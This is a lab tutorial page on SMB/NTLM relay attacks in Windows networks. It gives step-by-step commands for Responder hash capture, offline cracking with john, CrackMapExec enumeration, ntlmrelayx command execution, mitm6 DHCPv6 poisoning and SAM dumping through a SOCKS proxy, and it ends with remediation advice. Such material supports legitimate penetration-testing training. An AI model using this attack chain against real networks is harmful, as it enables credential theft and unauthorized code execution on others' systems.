---
description: Capture and relay NTLM authentication over SMB in an authorized Windows lab environment.
icon: network-wired
tags:
  - smb-relay
  - ntlm-relay
  - responder
  - ntlmrelayx
  - mitm6
  - windows-network-attacks
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
---

# SMB Relay in Windows Environments

SMB relay captures NTLM authentication and relays it to another host when SMB signing is not required. This workflow is intended for authorized Windows labs and internal assessments.

## Conditions to Verify

* SMB signing is not required on at least one target.
* The captured account has useful access on a relay target.
* Responder SMB and HTTP servers are disabled when `ntlmrelayx` handles the relay.
* Relay targets are listed in `targets.txt`.

## Capture NTLMv2 with Responder

```bash
python3 /usr/share/responder/Responder.py -I ens33 -w -d
```

<figure><img src="../.gitbook/assets/image (1688).png" alt="Responder listening for Windows name resolution traffic"><figcaption></figcaption></figure>

Windows networks often generate automatic authentication through software inventory, administration tasks, share access, and name resolution.

<figure><img src="../.gitbook/assets/image (1691).png" alt="Responder capturing NTLMv2 authentication"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1692).png" alt="Captured NTLMv2 hash output"><figcaption></figcaption></figure>

## Offline Cracking

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes
```

<figure><img src="../.gitbook/assets/image (1693).png" alt="John cracking captured NTLMv2 hash"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1694).png" alt="Recovered password from NTLMv2 hash"><figcaption></figcaption></figure>

## SMB Enumeration

```bash
crackmapexec smb 192.168.71.0/24
```

<figure><img src="../.gitbook/assets/image (1676).png" alt="CrackMapExec SMB scan"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1687).png" alt="SMB signing and host enumeration output"><figcaption></figcaption></figure>

Validate account rights:

```bash
crackmapexec smb 192.168.71.0/24 -u '<user>' -p '<password>'
```

<figure><img src="../.gitbook/assets/image (1680).png" alt="Validating SMB access with recovered credentials"><figcaption></figcaption></figure>

## Relay with ntlmrelayx

Disable SMB and HTTP in `Responder.conf`, then run Responder:

```bash
python3 /usr/share/responder/Responder.py -I ens33 -w -d
```

Start the relay:

```bash
ntlmrelayx.py -tf targets.txt -smb2support
```

<figure><img src="../.gitbook/assets/image (1681).png" alt="ntlmrelayx started with target file"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1682).png" alt="Successful SMB relay output"><figcaption></figcaption></figure>

## Command Execution Validation through Relay

When command execution is in scope, validate the relay with a low-impact command first:

```bash
ntlmrelayx.py -tf targets.txt -smb2support -c "whoami"
```

For a clearer proof, write the execution context to a temporary file on the relay target:

```bash
ntlmrelayx.py -tf targets.txt -smb2support -c "cmd /c whoami > C:\Windows\Temp\relay-check.txt"
```

<figure><img src="../.gitbook/assets/image (1684).png" alt="ntlmrelayx executing a PowerShell command"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (1686).png" alt="SMB relay command execution validation"><figcaption></figcaption></figure>

## IPv6 Variant with mitm6

```bash
mitm6 -d j0rdan.local
```

<figure><img src="../.gitbook/assets/image (2082).png" alt="mitm6 started against the lab domain"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (2084).png" alt="mitm6 DHCPv6 poisoning output"><figcaption></figcaption></figure>

IPv6 relay:

```bash
ntlmrelayx.py -6 -wh 192.168.71.128 -t smb://192.168.71.151 -socks -debug -smb2support
```

<figure><img src="../.gitbook/assets/image (2085).png" alt="ntlmrelayx IPv6 relay with SOCKS enabled"><figcaption></figcaption></figure>

Use the relay through the proxy:

```bash
proxychains cme smb 192.168.71.151 -u '<user>' -p '<password>' -d '<domain>' --sam
```

## Key Points

* SMB relay mainly depends on SMB signing not being required.
* Responder and `ntlmrelayx` must be configured so they do not compete for SMB or HTTP traffic.
* Remediate by requiring SMB signing, reducing NTLM usage, monitoring LLMNR/NBNS/WPAD abuse, and limiting local administrator rights.
